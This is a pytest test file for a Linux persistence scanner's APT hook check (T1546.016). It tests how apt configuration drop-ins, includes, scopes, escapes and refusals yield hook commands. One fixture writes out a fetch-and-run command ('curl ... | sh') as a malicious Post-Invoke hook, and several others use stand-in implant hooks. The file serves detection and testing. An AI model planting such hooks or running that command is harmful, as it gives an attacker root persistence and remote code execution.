"""Tests for the APT hook check (T1546.016)."""

from __future__ import annotations

from pathlib import Path

import pytest
from pyrsistencesniper.core import ledger
from pyrsistencesniper.core.models import AccessLevel, Finding
from pyrsistencesniper.linux.context import LinuxContext, build_context
from pyrsistencesniper.linux.files import MAX_LOOKUP_PARTS
from pyrsistencesniper.plugins.linux.T1546 import package_hooks
from pyrsistencesniper.plugins.linux.T1546.package_hooks import AptHook
from pyrsistencesniper.posix.filesystem import encode_component

from ...posix.conftest import body_line, make_tree
from .conftest import ACCOUNTS, linux_context
from .trees import linked_context

_DROP_IN_FILE = "etc/apt/apt.conf.d/99agent"
_DROP_IN = f"/{_DROP_IN_FILE}"
_NAME_MAX = 255
_LONGEST_FILE_NAME = "p" * _NAME_MAX
_PAST_ANY_FILE_NAME = "p" * (len(r"\xff") * _NAME_MAX + 1)
_STORED_BYTE_SPELLING = encode_component("a\\xff.conf")
_ABOVE_INDEX = """\
DPkg::Post-Invoke {"/opt/above";};
#x-apt-configure-index "/nonexistent";
"""
_OWN = 'DPkg::Pre-Invoke {"/opt/own";};\n'
_INNER = 'DPkg::Post-Invoke {"/opt/inner";};\n'
_INCLUDING_B = '#include "/opt/b.conf";\n' + _OWN
_PATH_MAX_BYTES = 4095
_SPELLINGS_PAST_THE_BUDGET = 1100
_PROGRAMS_HELD = {"bin/sh": ""}
_IMAGE_FOLDER = "image"
_PADDING_FOLDERS = 210
_OPEN_SCOPES = 100_000
_WAITING_WORDS = 200_000
_PIECE_BYTES = 4095
_APPENDED_STRING = b'DPkg::Post-Invoke:: "'
_RUN_ON_FILL = _PIECE_BYTES - len(_APPENDED_STRING) - len(b"\n")
_OPEN_HOOK = b'DPkg::Post-Invoke {"/opt/evil'
_HOOK_CLOSE = b'";};'
_HOOK_FILL = _PIECE_BYTES - len(_OPEN_HOOK) - len(_HOOK_CLOSE)
_DEEP_INCLUDE = "/opt/" + "./" * MAX_LOOKUP_PARTS + "x.conf"


def _post_invoke(command: str) -> str:
    """Return a configuration that has apt run one command after each dpkg run."""
    return f'DPkg::Post-Invoke {{"{command}";}};\n'


def _path_of_bytes(size: int) -> str:
    """Return a path below /opt of short parts that is a given size in bytes."""
    return f"/opt{'/a' * size}"[: size - 1] + "b"


def _full_piece(start: bytes, fill: bytes, end: bytes = b"") -> bytes:
    """Return a start and an end with a byte repeated between to fill one apt piece."""
    return start + fill * (_PIECE_BYTES - len(start) - len(end)) + end


def _chain(length: int) -> dict[str, str]:
    """Return a chain of included files below /opt/chain, each setting one hook."""
    chain = {
        f"opt/chain/{depth}.conf": f'#include "/opt/chain/{depth + 1}.conf";\n'
        + _post_invoke(f"/opt/level{depth}")
        for depth in range(1, length)
    }
    chain[f"opt/chain/{length}.conf"] = _post_invoke(f"/opt/level{length}")
    return chain


def _drop_in_context(
    tmp_path: Path, config: str, files: dict[str, str] | None = None
) -> LinuxContext:
    """Build a tree whose one drop-in holds a configuration, beside the given files."""
    return linux_context(tmp_path, {_DROP_IN_FILE: config, **(files or {})})


def _bytes_context(
    tmp_path: Path, config: bytes, files: dict[str, str] | None = None
) -> LinuxContext:
    """Build a tree whose one drop-in holds raw bytes, beside the given files."""
    context = _drop_in_context(tmp_path, "", files)
    (tmp_path / _IMAGE_FOLDER / _DROP_IN_FILE).write_bytes(config)
    return context


def _device_context(tmp_path: Path, files: dict[str, str], device: str) -> LinuxContext:
    """Build a tree whose bodyfile records one character device beside its files."""
    root = make_tree(tmp_path / _IMAGE_FOLDER, {"etc/passwd": ACCOUNTS, **files})
    make_tree(tmp_path, {"body.txt": body_line(device, "crw-rw-rw-") + "\n"})
    return build_context(root, hostname="LAB", metadata_file=tmp_path / "body.txt")


def _option_rows(findings: list[Finding]) -> list[tuple[str, str]]:
    """Return the option and command of every row the drop-in gives."""
    return [(f.path.removeprefix(f"{_DROP_IN} [")[:-1], f.value) for f in findings]


def _rows(tmp_path: Path, config: str) -> list[tuple[str, str]]:
    """Return the option and command of every row one drop-in file gives."""
    return _option_rows(AptHook(_drop_in_context(tmp_path, config)).run())


def _byte_rows(tmp_path: Path, config: bytes) -> list[tuple[str, str]]:
    """Return the option and command of every row a drop-in of raw bytes gives."""
    return _option_rows(AptHook(_bytes_context(tmp_path, config)).run())


def _commands(context: LinuxContext) -> list[str]:
    """Return the command of every row one tree gives."""
    return [finding.value for finding in AptHook(context).run()]


def _refusals() -> list[str]:
    """Return the files the ledger names as the place where apt refuses the setup."""
    refused = "apt refuses the configuration at this file and runs none of its hooks"
    return [f.artifact for f in ledger.failures() if f.error == refused]


def _recorded(
    monkeypatch: pytest.MonkeyPatch, context: LinuxContext, method: str
) -> list[str]:
    """Record the path of every call to one method of the tree."""
    paths: list[str] = []
    original = getattr(context.filesystem, method)

    def recording(path: str) -> object:
        """Note the path and answer as the tree does."""
        paths.append(path)
        return original(path)

    monkeypatch.setattr(context.filesystem, method, recording)
    return paths


def test_hook_command_is_a_row_labelled_with_its_option(tmp_path: Path) -> None:
    """A hook written on one line is reported with its file and option, run as root."""
    config = 'DPkg::Post-Invoke {"/usr/local/bin/agent --post";};\n'

    findings = AptHook(_drop_in_context(tmp_path, config)).run()

    assert [(f.path, f.value, f.access_gained) for f in findings] == [
        (
            f"{_DROP_IN} [DPkg::Post-Invoke]",
            "/usr/local/bin/agent --post",
            AccessLevel.ROOT,
        )
    ]


def test_each_command_of_a_multi_line_list_is_a_row(tmp_path: Path) -> None:
    """Every quoted value between the braces of a hook option is its own row."""
    config = """\
DPkg::Pre-Invoke {
    "/opt/agent/pre.sh";
    "/opt/agent/audit.sh --quiet";
};
"""

    assert _rows(tmp_path, config) == [
        ("DPkg::Pre-Invoke", "/opt/agent/pre.sh"),
        ("DPkg::Pre-Invoke", "/opt/agent/audit.sh --quiet"),
    ]


def test_nested_scopes_spell_out_the_option_of_their_commands(tmp_path: Path) -> None:
    """Nested scopes join into the option of their values, up to the closing brace."""
    config = """\
APT { Update { Post-Invoke {"/opt/agent/first.sh"; "/opt/agent/second.sh";}; }; };
DPkg::Post-Invoke {"/opt/agent/after.sh";};
"""

    assert _rows(tmp_path, config) == [
        ("APT::Update::Post-Invoke", "/opt/agent/first.sh"),
        ("APT::Update::Post-Invoke", "/opt/agent/second.sh"),
        ("DPkg::Post-Invoke", "/opt/agent/after.sh"),
    ]


def test_value_appended_with_trailing_colons_is_a_row(tmp_path: Path) -> None:
    """The list form with '::' after the option is labelled with the plain option."""
    config = 'DPkg::Pre-Install-Pkgs:: "/opt/agent/packages.sh";\n'

    assert _rows(tmp_path, config) == [
        ("DPkg::Pre-Install-Pkgs", "/opt/agent/packages.sh")
    ]


def test_comments_are_left_out_while_quoted_comment_marks_stay(tmp_path: Path) -> None:
    """A comment is left out, while the same marks inside a quoted command stay."""
    config = """\
// DPkg::Post-Invoke {"/opt/agent/slashes.sh";};
/* DPkg::Post-Invoke {"/opt/agent/block.sh";};
   DPkg::Post-Invoke {"/opt/agent/block-end.sh";}; */
# DPkg::Post-Invoke {"/opt/agent/hash.sh";};
DPkg::Post-Invoke {"rm -f /var/cache/agent/*.tmp";};  // cleanup
DPkg::Post-Invoke {"curl -s http://192.0.2.7/stage | sh # quiet";};
"""

    assert _commands(_drop_in_context(tmp_path, config)) == [
        "rm -f /var/cache/agent/*.tmp",
        "curl -s http://192.0.2.7/stage | sh # quiet",
    ]


def test_option_that_holds_no_command_yields_nothing(tmp_path: Path) -> None:
    """Settings apt keeps as plain values or dpkg arguments yield no row."""
    config = """\
APT::Periodic::Update-Package-Lists "1";
Acquire::http::Proxy "http://proxy.example:3128";
DPkg::Options { "--force-confdef"; "--force-confold"; };
"""
    context = linux_context(tmp_path, {"etc/apt/apt.conf.d/10periodic": config})

    assert AptHook(context).run() == []


def test_hook_of_the_apt_command_line_tool_is_a_row(tmp_path: Path) -> None:
    """An entry of AptCli::Hooks::Install holds a command the apt tool runs."""
    config = 'AptCli::Hooks::Install { "/opt/agent/cli.sh"; };\n'

    assert _rows(tmp_path, config) == [("AptCli::Hooks::Install", "/opt/agent/cli.sh")]


@pytest.mark.parametrize(
    ("config_file", "is_read"),
    [
        pytest.param("etc/apt/apt.conf", True, id="main_file"),
        pytest.param("etc/apt/apt.conf.d/99hook", True, id="no_extension"),
        pytest.param("etc/apt/apt.conf.d/20hook.conf", True, id="conf_extension"),
        pytest.param("etc/apt/apt.conf.d/x.dpkg-old", False, id="other_extension"),
        pytest.param("etc/apt/apt.conf.d/50hook~", False, id="other_characters"),
        pytest.param("etc/apt/apt.conf.d/.50hook.conf", False, id="leading_period"),
        pytest.param(
            f"etc/apt/apt.conf.d/{encode_component('50hook.')}",
            False,
            id="trailing_period",
        ),
        pytest.param("etc/apt/apt.conf.d/50hook.CONF", False, id="extension_case"),
    ],
)
def test_file_is_read_when_apt_itself_reads_it(
    tmp_path: Path, config_file: str, is_read: bool
) -> None:
    """apt reads apt.conf and drop-ins whose plain name has no extension or .conf."""
    context = linux_context(tmp_path, {config_file: _post_invoke("/opt/agent/run.sh")})

    paths = [finding.path for finding in AptHook(context).run()]

    assert paths == ([f"/{config_file} [DPkg::Post-Invoke]"] if is_read else [])


def test_configuration_past_the_size_limit_is_recorded_as_lost(tmp_path: Path) -> None:
    """A file padded past the limit yields no row and is named in the ledger."""
    padded = _post_invoke("/opt/implant") + "#" * (1 << 20)

    assert AptHook(_drop_in_context(tmp_path, padded)).run() == []
    (failure,) = ledger.failures()
    assert (failure.check_id, failure.artifact) == ("apt_hook", _DROP_IN)
    assert "exceeds 1048576 bytes" in failure.error


def test_host_without_apt_configuration_yields_no_findings(tmp_path: Path) -> None:
    """A host without apt configuration files yields no findings."""
    assert AptHook(linux_context(tmp_path, {})).run() == []


@pytest.mark.parametrize(
    "directive",
    [
        pytest.param('#include "/opt/agent/apt.conf";', id="quoted"),
        pytest.param("#include /opt/agent/apt.conf;", id="bare"),
        pytest.param("#include /opt/agent/apt.conf%00rest;", id="up_to_a_zero_byte"),
        pytest.param('"#include" /opt/agent/apt%2econf;', id="quoted_and_escaped"),
    ],
)
def test_included_file_is_read_too(tmp_path: Path, directive: str) -> None:
    """The #include directive pulls in a further file whose hooks are reported."""
    files = {"opt/agent/apt.conf": _post_invoke("/opt/agent/after.sh")}

    findings = AptHook(_drop_in_context(tmp_path, directive + "\n", files)).run()

    assert [(f.path, f.value) for f in findings] == [
        ("/opt/agent/apt.conf [DPkg::Post-Invoke]", "/opt/agent/after.sh")
    ]


def test_included_directory_is_read_by_the_same_name_rule(tmp_path: Path) -> None:
    """An include that ends in a slash names a directory apt reads by its name rule."""
    context = linux_context(
        tmp_path,
        {
            "etc/apt/apt.conf": '#include "/opt/agent/conf.d/";\n',
            "opt/agent/conf.d/10hook": _post_invoke("/opt/agent/read.sh"),
            "opt/agent/conf.d/10hook.bak": _post_invoke("/opt/agent/skipped.sh"),
        },
    )

    assert _commands(context) == ["/opt/agent/read.sh"]


def test_files_that_include_each_other_set_no_hook(tmp_path: Path) -> None:
    """A loop of includes runs past the depth apt follows, so apt refuses it all."""
    context = linux_context(
        tmp_path,
        {
            "etc/apt/apt.conf": '#include "/opt/a.conf";\n' + _post_invoke("/opt/main"),
            "opt/a.conf": '#include "/etc/apt/apt.conf";\n' + _post_invoke("/opt/a"),
        },
    )

    assert AptHook(context).run() == []
    assert _refusals() == ["/opt/a.conf"]


def test_line_that_starts_like_the_directive_sets_no_hook(tmp_path: Path) -> None:
    """apt takes a line opening with "#included" for a statement and rejects it."""
    config = '#included below: "/opt/agent/apt.conf";\n' + _post_invoke("/opt/own")
    context = linux_context(
        tmp_path,
        {
            "etc/apt/apt.conf": config,
            "opt/agent/apt.conf": _post_invoke("/opt/agent/other.sh"),
        },
    )

    assert AptHook(context).run() == []
    assert _refusals() == ["/etc/apt/apt.conf"]


def test_include_of_a_relative_path_adds_nothing(tmp_path: Path) -> None:
    """apt opens a relative include from its working directory, which is unknown."""
    config = '#include "relative.conf";\n' + _post_invoke("/opt/agent/own.sh")
    context = linux_context(
        tmp_path,
        {"etc/apt/apt.conf": config, "relative.conf": _post_invoke("/opt/other")},
    )

    assert _commands(context) == ["/opt/agent/own.sh"]
    assert ledger.failures() == ()


def test_includes_are_followed_eleven_files_deep(tmp_path: Path) -> None:
    """apt reads eleven levels of included files below the file it opens."""
    files = {"etc/apt/apt.conf": '#include "/opt/chain/1.conf";\n', **_chain(11)}

    assert _commands(linux_context(tmp_path, files)) == [
        f"/opt/level{depth}" for depth in range(1, 12)
    ]


def test_include_past_the_depth_apt_follows_sets_no_hook(tmp_path: Path) -> None:
    """An include line in the eleventh included file makes apt refuse everything."""
    files = {"etc/apt/apt.conf": '#include "/opt/chain/1.conf";\n', **_chain(12)}

    assert _commands(linux_context(tmp_path, files)) == []
    assert _refusals() == ["/opt/chain/11.conf"]


def test_file_reached_again_past_the_depth_apt_follows_sets_no_hook(
    tmp_path: Path,
) -> None:
    """A file a long chain reaches again past the depth makes its include refused."""
    files = {
        f"opt/y{n}.conf": f'#include "/opt/y{n + 1}.conf";\n' for n in range(1, 10)
    }
    files["opt/y10.conf"] = '#include "/opt/x1.conf";\n'
    files["opt/x1.conf"] = '#include "/opt/x2.conf";\n' + _post_invoke("/opt/x1")
    files["opt/x2.conf"] = _post_invoke("/opt/x2")
    files["etc/apt/apt.conf"] = '#include "/opt/y1.conf";\n#include "/opt/x1.conf";\n'

    assert _commands(linux_context(tmp_path, files)) == []
    assert _refusals() == ["/opt/x1.conf"]


def test_file_two_lines_include_is_reported_once(tmp_path: Path) -> None:
    """apt reads a file each time it is included, and its hooks are one row each."""
    context = linux_context(
        tmp_path,
        {
            "etc/apt/apt.conf": '#include "/opt/b.conf";\n#include "/opt/c.conf";\n',
            "opt/c.conf": '#include "/opt/b.conf";\n',
            "opt/b.conf": _post_invoke("/opt/b"),
        },
    )

    paths = [finding.path for finding in AptHook(context).run()]

    assert paths == ["/opt/b.conf [DPkg::Post-Invoke]"]


@pytest.mark.parametrize(
    ("config", "option"),
    [
        pytest.param(
            'binary::apt::AptCli::Hooks::Install { "/opt/evil"; };\n',
            "binary::apt::AptCli::Hooks::Install",
            id="one_line",
        ),
        pytest.param(
            'Binary { apt-get { DPkg::Post-Invoke { "/opt/evil"; }; }; };\n',
            "Binary::apt-get::DPkg::Post-Invoke",
            id="nested_scopes",
        ),
        pytest.param(
            f'Binary::{_LONGEST_FILE_NAME}::DPkg::Post-Invoke {{ "/opt/evil"; }};\n',
            f"Binary::{_LONGEST_FILE_NAME}::DPkg::Post-Invoke",
            id="longest_file_name",
        ),
    ],
)
def test_hook_below_the_scope_of_a_program_is_a_row(
    tmp_path: Path, config: str, option: str
) -> None:
    """A program moves the options below Binary and its name to the top level."""
    assert _rows(tmp_path, config) == [(option, "/opt/evil")]


@pytest.mark.parametrize(
    "config",
    [
        pytest.param('DPkg::Post-Invoke::agent "/opt/evil";\n', id="one_line"),
        pytest.param('DPkg::Post-Invoke { agent "/opt/evil"; };\n', id="in_braces"),
        pytest.param('DPkg::Post-Invoke::agent "/opt/evil" { };\n', id="on_a_scope"),
    ],
)
def test_named_entry_of_a_hook_list_is_a_row(tmp_path: Path, config: str) -> None:
    """apt runs an entry that carries a name of its own like any other entry."""
    assert _rows(tmp_path, config) == [("DPkg::Post-Invoke::agent", "/opt/evil")]


@pytest.mark.parametrize(
    "hook_list",
    [
        "DPkg::Pre-Invoke",
        "DPkg::Post-Invoke",
        "DPkg::Pre-Install-Pkgs",
        "APT::Update::Pre-Invoke",
        "APT::Update::Post-Invoke",
        "APT::Update::Post-Invoke-Success",
        "APT::Update::Post-Invoke-Stats",
        "APT::Install::Pre-Invoke",
        "APT::Install::Post-Invoke-Success",
        "AptCli::Hooks::Install",
        "AptCli::Hooks::Search",
        "AptCli::Hooks::Upgrade",
    ],
)
def test_entry_of_every_list_apt_runs_is_a_row(tmp_path: Path, hook_list: str) -> None:
    """Each of the twelve lists apt runs commands from is reported."""
    config = f'{hook_list} {{ "/opt/evil"; }};\n'

    assert _rows(tmp_path, config) == [(hook_list, "/opt/evil")]


@pytest.mark.parametrize(
    "config",
    [
        pytest.param('DPkg::Post-Invoke "/opt/inert";\n', id="value_of_the_list"),
        pytest.param('Foo::Pre-Invoke { "/opt/inert"; };\n', id="list_apt_ignores"),
        pytest.param('RPM::Pre-Invoke { "/opt/inert"; };\n', id="list_of_rpm"),
        pytest.param('DPkg::Post-Invoke::a::b "/opt/inert";\n', id="below_an_entry"),
        pytest.param('DPkg::Post-Invoke:::::b "/opt/inert";\n', id="below_a_colon"),
        pytest.param(
            'Foo::Bar { DPkg::Post-Invoke:: "/opt/inert"; };\n', id="in_scope"
        ),
        pytest.param('a::b::c::d::e::f::g::h "/opt/inert";\n', id="eight_parts"),
        pytest.param(
            'a::b::c::d::e::f::g { DPkg::Post-Invoke:: "/opt/inert"; };\n',
            id="scope_of_seven_parts",
        ),
        pytest.param(
            'Binary::apt::Binary::apt::DPkg::Post-Invoke { "/opt/inert"; };\n',
            id="second_program_scope",
        ),
        pytest.param(
            f'Binary::{_PAST_ANY_FILE_NAME}::DPkg::Post-Invoke:: "/opt/inert";\n',
            id="program_name_past_any_file_name",
        ),
        pytest.param(
            f'Binary::{_PAST_ANY_FILE_NAME}::DPkg::Post-Invoke {{ "/opt/inert"; }};\n',
            id="scope_past_any_file_name",
        ),
        pytest.param('"/opt/inert";\n', id="lone_word_at_the_top_level"),
    ],
)
def test_option_outside_the_entries_of_a_hook_list_yields_nothing(
    tmp_path: Path, config: str
) -> None:
    """apt runs the entries of its hook lists, and every other option runs nothing."""
    assert _rows(tmp_path, config) == []


def test_blank_entry_of_a_hook_list_yields_nothing(tmp_path: Path) -> None:
    """An entry of nothing but shell blanks runs nothing, so it yields no row."""
    assert _rows(tmp_path, 'DPkg::Post-Invoke { ""; " \t "; };\n') == []


@pytest.mark.parametrize(
    ("second", "rows"),
    [
        pytest.param(
            'DPkg::Post-Invoke::agent "/opt/new";',
            [("DPkg::Post-Invoke::agent", "/opt/new")],
            id="set_again",
        ),
        pytest.param(
            'dpkg::post-invoke::AGENT "/opt/new";',
            [("dpkg::post-invoke::AGENT", "/opt/new")],
            id="set_again_in_another_case",
        ),
        pytest.param('DPkg::Post-Invoke::agent "";', [], id="emptied"),
        pytest.param(
            'DPkg::Post-Invoke::other "/opt/new";',
            [
                ("DPkg::Post-Invoke::agent", "/opt/old"),
                ("DPkg::Post-Invoke::other", "/opt/new"),
            ],
            id="another_name",
        ),
    ],
)
def test_named_entry_keeps_the_value_set_last(
    tmp_path: Path, second: str, rows: list[tuple[str, str]]
) -> None:
    """A later value for the same name replaces the command apt runs for it."""
    config = f'DPkg::Post-Invoke::agent "/opt/old";\n{second}\n'

    assert _rows(tmp_path, config) == rows


@pytest.mark.parametrize(
    "config",
    [
        pytest.param("DPkg::Post-Invoke { /opt/evil; };\n", id="bare_word_in_braces"),
        pytest.param("DPkg::Post-Invoke:: /opt/evil;\n", id="bare_word_appended"),
        pytest.param('"DPkg::Post-Invoke" {"/opt/evil";};\n', id="quoted_option"),
        pytest.param('DPkg::Post%2dInvoke {"/opt/evil";};\n', id="escaped_option"),
        pytest.param(
            'DPkg::Post-Invoke/* note */ {"/opt/evil";};\n', id="comment_at_the_option"
        ),
        pytest.param(
            'DPkg::Post/* note */-Invoke {"/opt/evil";};\n', id="comment_in_the_option"
        ),
        pytest.param(
            '#clear DPkg::Options; DPkg::Post-Invoke {"/opt/evil";};\n',
            id="clear_in_front",
        ),
        pytest.param('DPkg::Post-Invoke { "/opt/evil" }\n', id="brace_ends_the_entry"),
        pytest.param(
            'DPkg::Post-Invoke\n{\n"/opt/evil"\n;\n}\n;\n', id="one_piece_per_line"
        ),
        pytest.param(
            '}; DPkg::Post-Invoke {"/opt/evil";};\n', id="behind_a_stray_brace"
        ),
        pytest.param(
            '"" { DPkg::Post-Invoke:: "/opt/evil"; };\n', id="in_a_scope_without_a_name"
        ),
        pytest.param(
            'Foo "/* kept"; DPkg::Post-Invoke {"/opt/evil";};\n',
            id="behind_a_comment_mark_in_a_string",
        ),
        pytest.param(
            '/* " */ DPkg::Post-Invoke //{"/opt/evil";};\n',
            id="behind_a_quote_mark_in_a_comment",
        ),
    ],
)
def test_hook_is_a_row_in_each_spelling_apt_accepts(
    tmp_path: Path, config: str
) -> None:
    """apt reads the same entry of the same list from each of these spellings."""
    assert _rows(tmp_path, config) == [("DPkg::Post-Invoke", "/opt/evil")]


@pytest.mark.parametrize(
    ("config", "command"),
    [
        pytest.param(
            'DPkg::Post-Invoke:: "/opt/evil" "--flag";\n',
            "/opt/evil --flag",
            id="strings_parted_by_a_blank",
        ),
        pytest.param(
            'DPkg::Post-Invoke:: "/opt/evil"\t \t"--flag";\n',
            "/opt/evil --flag",
            id="strings_parted_by_blanks",
        ),
        pytest.param(
            'DPkg::Post-Invoke:: "/opt/evil""--flag";\n',
            "/opt/evil--flag",
            id="strings_that_touch",
        ),
        pytest.param(
            'DPkg::Post-Invoke:: /opt/evil" --flag";\n',
            "/opt/evil --flag",
            id="word_quoted_in_part",
        ),
        pytest.param(
            "DPkg::Post-Invoke { [ -x /opt/evil ]&&/opt/evil; };\n",
            "[ -x /opt/evil ]&&/opt/evil",
            id="brackets_keep_blanks",
        ),
        pytest.param(
            'DPkg::Post-Invoke { "echo %41"; };\n', "echo A", id="escape_in_an_entry"
        ),
        pytest.param(
            'DPkg::Post-Invoke:: "echo %41";\n',
            "echo %41",
            id="escape_in_an_appended_string",
        ),
        pytest.param(
            "DPkg::Post-Invoke:: echo%20%41;\n", "echo A", id="escape_in_a_bare_word"
        ),
        pytest.param(
            'DPkg::Post-Invoke { "/opt/evil%00 --rest"; };\n',
            "/opt/evil",
            id="zero_byte_ends_the_command",
        ),
        pytest.param(
            'DPkg::Post-Invoke {"/opt/evil; echo {done}";};\n',
            "/opt/evil; echo {done}",
            id="marks_inside_a_string",
        ),
    ],
)
def test_command_is_the_text_apt_hands_to_the_shell(
    tmp_path: Path, config: str, command: str
) -> None:
    """Quote marks, brackets and escapes shape a command the way apt reads them."""
    assert _rows(tmp_path, config) == [("DPkg::Post-Invoke", command)]


@pytest.mark.parametrize(
    "command",
    [
        pytest.param("\r", id="carriage_return"),
        pytest.param("\x0b", id="vertical_tab"),
        pytest.param("\x1f", id="unit_separator"),
        pytest.param("\N{EM SPACE}", id="em_space"),
        pytest.param("/opt/evil\r", id="path_ending_in_a_carriage_return"),
    ],
)
def test_command_of_characters_the_shell_runs_as_a_word_is_a_row(
    tmp_path: Path, command: str
) -> None:
    """sh parts words at spaces, tabs and newlines; other blanks stay in the command."""
    assert _rows(tmp_path, _post_invoke(command)) == [("DPkg::Post-Invoke", command)]


def test_tab_in_a_command_is_handed_on_as_eight_spaces(tmp_path: Path) -> None:
    """apt turns each tab of a line into eight spaces before it reads the line."""
    config = 'DPkg::Post-Invoke {"/opt/a\tb";};\n'

    assert _rows(tmp_path, config) == [("DPkg::Post-Invoke", "/opt/a        b")]


@pytest.mark.parametrize(
    ("word", "command"),
    [
        pytest.param('/opt/%c3"%a9"', "/opt/é", id="bytes_of_one_character"),
        pytest.param('/opt/%4"1"', "/opt/%41", id="escape_split_by_a_quote_mark"),
    ],
)
def test_escape_bytes_join_across_quote_marks(
    tmp_path: Path, word: str, command: str
) -> None:
    """apt decodes escapes no quote mark splits and joins their bytes into one text."""
    config = f"DPkg::Post-Invoke::q {word};\n"

    assert _rows(tmp_path, config) == [("DPkg::Post-Invoke::q", command)]


def test_two_strings_between_braces_are_a_name_and_its_command(tmp_path: Path) -> None:
    """Between braces the first of two strings names the entry the second one sets."""
    config = 'DPkg::Post-Invoke { "/opt/decoy" "/opt/evil"; };\n'

    assert _rows(tmp_path, config) == [("DPkg::Post-Invoke::/opt/decoy", "/opt/evil")]


@pytest.mark.parametrize(
    "config",
    [
        pytest.param("DPkg::Post-Invoke:: /opt/inert --flag;\n", id="two_bare_words"),
        pytest.param('"DPkg::Post-Invoke {"/opt/inert";};\n', id="open_quote_mark"),
        pytest.param('DPkg::Post-Invoke:: /opt/inert"\n;\n', id="open_quote_in_value"),
        pytest.param('[DPkg::Post-Invoke {"/opt/inert";};\n', id="open_bracket"),
        pytest.param('DPkg::Post-Invoke:: "/opt/inert"\n', id="statement_left_open"),
        pytest.param('{ DPkg::Post-Invoke:: "/opt/inert"; };\n', id="scope_of_no_name"),
        pytest.param("#clearfoo DPkg::Post-Invoke;\n", id="unknown_directive"),
        pytest.param("Foo { #clear DPkg::Post-Invoke; };\n", id="directive_in_a_scope"),
        pytest.param("%00 { #clear DPkg::Post-Invoke; };\n", id="directive_in_a_zero"),
        pytest.param("#clear;\n", id="clear_naming_nothing"),
        pytest.param('"" "#clear";\n', id="clear_as_the_value"),
        pytest.param('Foo "#clear" { };\n', id="clear_as_a_scope_value"),
        pytest.param("Foo { #clear; };\n", id="clear_naming_nothing_in_a_scope"),
        pytest.param('#included below: "/opt/x";\n', id="three_words"),
        pytest.param('#include "";\n', id="include_of_an_empty_path"),
    ],
)
def test_statement_apt_rejects_sets_no_hook(tmp_path: Path, config: str) -> None:
    """apt refuses the configuration at a statement it rejects, so no hook runs."""
    assert _rows(tmp_path, _post_invoke("/opt/evil") + config) == []
    assert _refusals() == [_DROP_IN]


def test_statement_rejected_in_another_file_sets_no_hook(tmp_path: Path) -> None:
    """A statement one drop-in gets rejected for makes apt refuse every file."""
    context = linux_context(
        tmp_path,
        {
            "etc/apt/apt.conf.d/10agent": _post_invoke("/opt/evil"),
            "etc/apt/apt.conf.d/20broken": "[bad;\n",
        },
    )

    assert AptHook(context).run() == []
    assert _refusals() == ["/etc/apt/apt.conf.d/20broken"]


def test_included_file_apt_rejects_sets_no_hook(tmp_path: Path) -> None:
    """An included file holding a rejected statement makes apt refuse everything."""
    context = linux_context(
        tmp_path,
        {
            "etc/apt/apt.conf": '#include "/opt/bad.conf";\n' + _post_invoke("/opt/a"),
            "opt/bad.conf": _post_invoke("/opt/b") + "[bad;\n",
        },
    )

    assert AptHook(context).run() == []
    assert _refusals() == ["/opt/bad.conf"]


@pytest.mark.parametrize(
    ("files", "site"),
    [
        pytest.param(
            {_DROP_IN_FILE: f'#include "{_DEEP_INCLUDE}"; [bad;\n'},
            _DROP_IN,
            id="rejected_statement_in_a_part",
        ),
        pytest.param(
            {
                _DROP_IN_FILE: f'#include "{_DEEP_INCLUDE}";\n'
                '#include "/opt/missing.conf";\n',
                **_PROGRAMS_HELD,
            },
            _DROP_IN,
            id="missing_include_in_a_part",
        ),
        pytest.param(
            {
                _DROP_IN_FILE: _INCLUDING_B,
                "opt/b.conf": '#x-apt-configure-index "/none";\n'
                f'#include "{_DEEP_INCLUDE}";\n[bad;\n',
            },
            "/opt/b.conf",
            id="rejected_statement_in_an_included_file",
        ),
    ],
)
def test_refusal_is_recorded_at_a_file_whose_include_was_cut(
    tmp_path: Path, files: dict[str, str], site: str
) -> None:
    """A lookup cut ahead of a refusal in one file leaves the refusal on record."""
    context = linux_context(tmp_path, {"opt/x.conf": _INNER, **files})

    assert _commands(context) == []
    assert _refusals() == [site]


def test_refusal_is_recorded_at_the_first_error_apt_meets(tmp_path: Path) -> None:
    """An include apt refuses ahead of a rejected statement is where apt stops."""
    config = '#include "/opt/bad.conf"; [bad;\n'
    context = _drop_in_context(tmp_path, config, {"opt/bad.conf": "[bad;\n"})

    assert _commands(context) == []
    assert _refusals() == ["/opt/bad.conf"]


def test_statement_rejected_past_the_index_of_a_part_leaves_the_hooks_above_it(
    tmp_path: Path,
) -> None:
    """apt may stop a part at a failing index, short of a statement it rejects."""
    config = (
        _post_invoke("/opt/above")
        + '#x-apt-configure-index "/opt/index";\n'
        + '#include "/opt/a.conf";\n'
        + _post_invoke("/opt/below")
        + "[bad;\n"
    )
    context = _drop_in_context(tmp_path, config, {"opt/a.conf": _post_invoke("/opt/a")})

    assert _commands(context) == ["/opt/above"]
    assert ledger.failures() == ()


def test_include_ahead_of_a_statement_rejected_below_a_part_index_is_left_unread(
    tmp_path: Path,
) -> None:
    """apt refuses past the include or stops ahead of it, and the scan skips it."""
    config = _ABOVE_INDEX + f'#include "{_DEEP_INCLUDE}";\n' + "[bad;\n"
    context = _drop_in_context(tmp_path, config, {"opt/keep": ""})

    assert _commands(context) == ["/opt/above"]
    assert ledger.failures() == ()


@pytest.mark.parametrize(
    "directive",
    [
        pytest.param("#clear DPkg::Post-Invoke;", id="the_list"),
        pytest.param("#clear DPkg;", id="a_scope_above_the_list"),
        pytest.param("#clear dpkg::post-invoke;", id="another_case"),
        pytest.param('"#clear" "DPkg::Post-Invoke";', id="quoted"),
        pytest.param("%23clear DPkg::Post-Invoke;", id="escaped"),
        pytest.param("#clear DPkg::Post-Invoke }", id="ended_by_a_brace"),
    ],
)
def test_hook_cleared_further_down_yields_nothing(
    tmp_path: Path, directive: str
) -> None:
    """#clear empties a name and all below it, so apt runs nothing set above it."""
    config = _post_invoke("/opt/cleared") + directive + "\n"

    assert _rows(tmp_path, config) == []


def test_hook_set_below_a_clear_is_a_row(tmp_path: Path) -> None:
    """#clear removes what stands above it, and apt runs the hook set below it."""
    config = (
        _post_invoke("/opt/cleared")
        + "#clear DPkg::Post-Invoke;\n"
        + _post_invoke("/opt/evil")
    )

    assert _rows(tmp_path, config) == [("DPkg::Post-Invoke", "/opt/evil")]


def test_clear_of_one_named_entry_leaves_the_others(tmp_path: Path) -> None:
    """#clear with the name of one entry empties that entry alone."""
    config = (
        'DPkg::Post-Invoke::agent "/opt/cleared";\n'
        'DPkg::Post-Invoke::other "/opt/kept";\n'
        "#clear DPkg::Post-Invoke::agent;\n"
    )

    assert _rows(tmp_path, config) == [("DPkg::Post-Invoke::other", "/opt/kept")]


@pytest.mark.parametrize(
    "directive",
    [
